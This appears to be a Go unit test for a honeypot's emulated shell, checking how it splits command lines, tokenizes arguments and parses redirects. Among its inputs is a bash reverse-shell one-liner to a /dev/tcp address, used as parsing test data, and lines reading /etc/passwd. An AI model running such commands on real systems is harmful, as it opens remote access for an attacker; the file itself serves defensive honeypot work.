// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"reflect"
	"strings"
	"testing"
)

func TestSplitCommandsAndArgv(t *testing.T) {
	split := []struct {
		line string
		want []string
	}{
		{"whoami; ls && cat a || id", []string{"whoami", "ls", "cat a", "id"}},
		{`echo 'a;b'; id`, []string{`echo 'a;b'`, "id"}},
		{`echo "a && b" || id`, []string{`echo "a && b"`, "id"}},
		{`echo a\;b`, []string{`echo a\;b`}},
		{"id\nwhoami\n", []string{"id", "whoami"}},
		{" ;; ; ", nil},
		{"cat a | grep b; id", []string{"cat a | grep b", "id"}},
		{"sleep 1 & id", []string{"sleep 1", "id"}},
		{"ls 2>&1 &>/dev/null |& cat", []string{"ls 2>&1 &>/dev/null |& cat"}},
		{"(cd /tmp; ls) && { id; whoami; }", []string{"(cd /tmp; ls)", "{ id; whoami; }"}},
		{"echo $(id; whoami) `a;b`; id", []string{"echo $(id; whoami) `a;b`", "id"}},
		{"echo 'unterminated; id", []string{"echo 'unterminated; id"}},
	}
	for _, c := range split {
		if got := splitCommands(c.line); !reflect.DeepEqual(got, c.want) {
			t.Errorf("splitCommands(%q) = %q, want %q", c.line, got, c.want)
		}
	}
	if got := splitCommands(strings.Repeat("id;", 17)); len(got) != shellMaxPerLine {
		t.Errorf("17 commands on a line gave %d, want %d", len(got), shellMaxPerLine)
	}

	const home = "/home/alice"
	argv := []struct {
		cmd  string
		want []string
	}{
		{`cat "my file.txt" ~/x`, []string{"cat", "my file.txt", "/home/alice/x"}},
		{"cd ~", []string{"cd", "/home/alice"}},
		{"cd '~' a~", []string{"cd", "~", "a~"}},
		{"cat /etc/passwd | grep root", []string{"cat", "/etc/passwd"}},
		{"cat a > /tmp/b", []string{"cat", "a"}},
		{"cat a>/tmp/b", []string{"cat", "a"}},
		{"ls /nope 2>/dev/null", []string{"ls", "/nope"}},
		{"cat < /etc/passwd", []string{"cat"}},
		{"sleep 1 & id", []string{"sleep", "1"}},
		{"ls $(id) `id` *", []string{"ls", "*"}},
		{"ls {a,b} $HOME", []string{"ls", "{a,b}", "/home/alice"}},
		{`echo "$(id)" "$USER" '$USER' a$NOPE`, []string{"echo", "", "alice", "$USER", "a"}},
		{`echo a\ b "c\"d" 'e\f'`, []string{"echo", "a b", `c"d`, `e\f`}},
		{`echo "unterminated  rest | x`, []string{"echo", "unterminated  rest | x"}},
		{"echo 'a b", []string{"echo", "a b"}},
		{"  \t ", nil},
		{"id # comment", []string{"id"}},
	}
	for _, c := range argv {
		if got := shellArgv(c.cmd, home); !reflect.DeepEqual(got, c.want) {
			t.Errorf("shellArgv(%q) = %q, want %q", c.cmd, got, c.want)
		}
	}

	// The operators of a list, and the commands of a pipeline.
	if got := splitCommandList("a; b && c || d & e"); !reflect.DeepEqual(got, []shellListItem{{"a", ""}, {"b", ";"}, {"c", "&&"}, {"d", "||"}, {"e", "&"}}) {
		t.Errorf("splitCommandList: %q", got)
	}
	if got := splitPipeline("a | b |& c '|' d"); !reflect.DeepEqual(got, []shellStage{{"a", false}, {"b", true}, {"c '|' d", false}}) {
		t.Errorf("splitPipeline: %+v", got)
	}

	// Redirects, read in order with their descriptors.
	e := &shellEnv{Home: home, User: "alice", Cwd: home}
	for cmd, want := range map[string][]shellRedir{
		"cat a > /tmp/b":         {{fd: 1, op: ">", target: "/tmp/b"}},
		"cat a >> /tmp/b":        {{fd: 1, op: ">>", target: "/tmp/b"}},
		"cat a 1>/tmp/b":         {{fd: 1, op: ">", target: "/tmp/b"}},
		"cat a &>/dev/null":      {{fd: -1, op: ">", target: "/dev/null"}},
		"cat a 2>/dev/null":      {{fd: 2, op: ">", target: "/dev/null"}},
		"cat a '>' b":            nil,
		"cat a":                  nil,
		`cat "a > b"`:            nil,
		"ls >/dev/null 2>&1":     {{fd: 1, op: ">", target: "/dev/null"}, {fd: 2, op: "dup", target: "1", dup: 1}},
		"ls 2>/dev/null >/tmp/x": {{fd: 2, op: ">", target: "/dev/null"}, {fd: 1, op: ">", target: "/tmp/x"}},
		"cat < /etc/passwd":      {{fd: 0, op: "<", target: "/etc/passwd"}},
		"bash -i >& /dev/tcp/198.51.100.7/4444 0>&1": {{fd: -1, op: ">", target: "/dev/tcp/198.51.100.7/4444"}, {fd: 0, op: "dup", target: "1", dup: 1}},
	} {
		if got := e.parseSimple(cmd).redirs; !reflect.DeepEqual(got, want) {
			t.Errorf("parseSimple(%q).redirs = %+v, want %+v", cmd, got, want)
		}
	}
	if sc := e.parseSimple("A=1 B=$A x=y cmd C=2"); !reflect.DeepEqual(sc.assigns, []string{"A=1", "B=", "x=y"}) || !reflect.DeepEqual(sc.argv, []string{"cmd", "C=2"}) {
		t.Errorf("assignments: %+v", sc)
	}
}
